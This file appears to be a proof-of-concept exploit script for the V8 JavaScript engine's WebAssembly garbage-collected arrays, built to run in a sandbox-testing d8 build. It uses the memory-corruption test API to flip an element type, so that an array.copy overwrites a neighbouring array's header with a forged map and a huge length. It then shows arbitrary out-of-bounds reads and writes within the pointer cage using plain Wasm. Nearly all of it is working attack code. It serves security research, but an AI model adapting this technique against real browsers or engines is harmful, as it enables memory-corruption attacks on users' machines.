// Test-API-only escalation probe for the V8 15.8.62.94 Wasm GC array.copy
// TypeInfo/stride mismatch. Isolated x64 d8 built with
// v8_enable_memory_corruption_api, run with --sandbox-testing +
// --allow-natives-syntax.
//
// Step A: with the i8 TypeInfo intact, an array.copy helper call writes exactly
//         `length` bytes and stays inside the destination.
// Step B: after flipping only the shared i8 WasmTypeInfo element type to
//         externref (Map stride byte stays 1), the reference path advances one
//         4-byte tagged slot per element, so the write spans 4 * length bytes.
// Step C: aiming that span at the neighbour object restores its Map and enlarges
//         its length; afterwards plain Wasm reads/writes far cage offsets with
//         no further use of the corruption API.

d8.file.execute('pocs/lib/wasm-module-builder.js');

if (typeof Sandbox !== 'object' ||
    typeof Sandbox.corruptObjectField !== 'function' ||
    typeof Sandbox.MemoryView !== 'function') {
  throw new Error('requires the sandbox-testing memory corruption API');
}

const memory = new DataView(new Sandbox.MemoryView(0, 0x100000000));
const off = (o) => Sandbox.getAddressOf(o);
const r32 = (o) => memory.getUint32(o, true);   // o is a cage offset
const w32 = (o, v) => memory.setUint32(o, v, true);
const r8 = (o) => memory.getUint8(o);

const LEN_SRC = 512, LEN_A = 64, LEN_B = 64, LEN_S = 512, LEN_T = 65536;
const LEN_X = 64;

const builder = new WasmModuleBuilder();
const $u8 = builder.addArray(kWasmI8, {mutability: true});
const $ref = builder.addArray(kWasmExternRef, {mutability: true});
const refT = wasmRefType($u8);

builder.addFunction('alloc_u8', makeSig([kWasmI32], [refT]))
    .addBody([kExprLocalGet, 0, kGCPrefix, kExprArrayNewDefault, $u8])
    .exportFunc();
builder.addFunction('alloc_ref', makeSig([kWasmI32], [wasmRefType($ref)]))
    .addBody([kExprLocalGet, 0, kGCPrefix, kExprArrayNewDefault, $ref])
    .exportFunc();
builder.addFunction('copy_u8',
    makeSig([refT, kWasmI32, refT, kWasmI32, kWasmI32], []))
    .addBody([kExprLocalGet, 0, kExprLocalGet, 1, kExprLocalGet, 2,
              kExprLocalGet, 3, kExprLocalGet, 4, kGCPrefix, kExprArrayCopy,
              $u8, $u8])
    .exportFunc();
builder.addFunction('get_u8', makeSig([refT, kWasmI32], [kWasmI32]))
    .addBody([kExprLocalGet, 0, kExprLocalGet, 1, kGCPrefix, kExprArrayGetU,
              $u8])
    .exportFunc();
builder.addFunction('set_u8', makeSig([refT, kWasmI32, kWasmI32], []))
    .addBody([kExprLocalGet, 0, kExprLocalGet, 1, kExprLocalGet, 2,
              kGCPrefix, kExprArraySet, $u8])
    .exportFunc();
builder.addFunction('len_u8', makeSig([refT], [kWasmI32]))
    .addBody([kExprLocalGet, 0, kGCPrefix, kExprArrayLen])
    .exportFunc();

const x = builder.instantiate().exports;

// src feeds the crafted bytes, A is the copy destination, B is the victim right
// after A, S is a sacrificial neighbour that may be overwritten, T is a wide
// array used for the far access, and src2/A2 are used for the small-span probe.
const src = x.alloc_u8(LEN_SRC);
const A = x.alloc_u8(LEN_A);
const B = x.alloc_u8(LEN_B);
const S = x.alloc_u8(LEN_S);
const T = x.alloc_u8(LEN_T);
const refProbe = x.alloc_ref(1);
const src2 = x.alloc_u8(LEN_X);
const A2 = x.alloc_u8(LEN_X);

const oSrc = off(src), oA = off(A), oB = off(B), oS = off(S), oT = off(T);
const oR = off(refProbe), oS2 = off(src2), oA2 = off(A2);
function dump(o, k) { let s = ''; for (let i = 0; i < k; i += 4) s += r32(o + i) + ' '; return s.trim(); }
print('LAYOUT src=' + oSrc + ' A=' + oA + ' B=' + oB + ' S=' + oS + ' T=' + oT +
      ' ref=' + oR + ' A2=' + oA2);
print('FIELDS A=[' + dump(oA, 16) + '] B=[' + dump(oB, 16) + ']');

// Geometry from behaviour: element area start and raw int32 length field.
x.set_u8(A, 0, 0x5a);
let header = -1;
for (let h = 0; h <= 32; h++) if (r8(oA + h) === 0x5a) { header = h; break; }
let lenField = -1;
for (let k = 0; k <= 16; k += 4) if (r32(oA + k) === LEN_A) { lenField = k; break; }
const mapA = r32(oA), mapB = r32(oB);
print('GEOMETRY header=' + header + ' lenField=' + lenField +
      ' deltaAB=' + (oB - oA) + ' deltaAT=' + (oT - oA) +
      ' sameMap=' + (mapA === mapB) + ' mapB=' + mapB);
if (header < 0 || lenField < 0) throw new Error('geometry not resolved');

const target = oB - oA - header;
if (target < 0) throw new Error('victim is not after the destination');

// CONTROL: i8 copy of 64 elements touches only A's own payload.
for (let i = 0; i < LEN_SRC; i++) x.set_u8(src, i, 0x11);
for (let i = 0; i < LEN_A; i++) x.set_u8(A, i, 0xaa);
x.copy_u8(A, 0, src, 0, LEN_A);
let span = 0;
while (span < 400 && r8(oA + header + span) === 0x11) span++;
print('CONTROL untouched=' + (r32(oB) === mapB &&
      r32(oB + lenField) === LEN_B) + ' measuredSpan=' + span +
      ' expected=' + LEN_A);

// Metadata needed for the flip, read while everything is still consistent.
const refMap = r32(oR);
const refTi = r32(refMap + 0x14 - 1);
const refElem = r32(refTi + 0x8 - 1);
const ti = r32(mapA + 0x14 - 1);
const oldElem = r32(ti + 0x8 - 1);
print('META refElem=' + refElem + ' oldElem=' + oldElem + ' ti=' + ti);

// Craft: keep B's Map, keep every copied slot a valid tagged value.
const kHuge = 0x01000000;            // 16 Mi elements
const hugeLen = kHuge;               // length is a raw int32
function put32(at, v) {
  for (let i = 0; i < 4; i++) x.set_u8(src, at + i, (v >>> (8 * i)) & 0xff);
}
for (let i = 0; i < target + 16; i++) x.set_u8(src, i, 0);
put32(target, mapB);
put32(target + lenField, hugeLen);
print('CRAFT target=' + target + ' mapB=' + mapB + ' huge=' + hugeLen);

%WasmTierUpFunction(x.copy_u8);
print('TIERUP ok');

// Flip only the shared element type; the Map stride byte stays 1.
w32(ti + 0x8 - 1, refElem);
print('FLIPPED');

// Small-span probe on the two extra arrays: 21 elements must span 84 bytes.
x.copy_u8(A2, 0, src2, 0, 21);
let span2 = 0;
while (span2 < 400 && r8(oA2 + header + span2) === 0) span2++;
print('SMALL_SPAN_PROBE a2len=' + x.len_u8(A2) + ' mapOk=' + (r32(oA2) === mapA));

// Targeted hijack: 64 elements span 256 bytes, covering B's header.
x.copy_u8(A, 0, src, 0, LEN_A);
print('AFTER B=[' + dump(oB, 16) + '] mapOk=' + (r32(oB) === mapB) +
      ' lenOk=' + (r32(oB + lenField) === hugeLen));
if (r32(oB) !== mapB || r32(oB + lenField) !== hugeLen) {
  throw new Error('header hijack did not land as predicted');
}

// No MemoryView / corruptObjectField from here on: plain Wasm only.
print('WASM len_u8(B)=' + x.len_u8(B) + ' expected=' + kHuge);

const iFar = (oT - oB) + (LEN_T - 1);
const addr = oB + header + iFar;
const memVal = r8(addr);
const wasmVal = x.get_u8(B, iFar) & 0xff;
print('FAR_READ index=' + iFar + ' addr=' + addr + ' wasm=' + wasmVal +
      ' memview=' + memVal + ' match=' + (wasmVal === memVal));

const marker = (memVal + 0x41) & 0xff;
x.set_u8(B, iFar, marker);
print('FAR_WRITE addr=' + addr + ' wrote=' + marker + ' observed=' + r8(addr) +
      ' match=' + (r8(addr) === marker));

print('CEILING cage-relative compressed pointers only; span=' + kHuge +
      ' bytes; no out-of-cage access attempted');
print('DONE_NO_CRASH');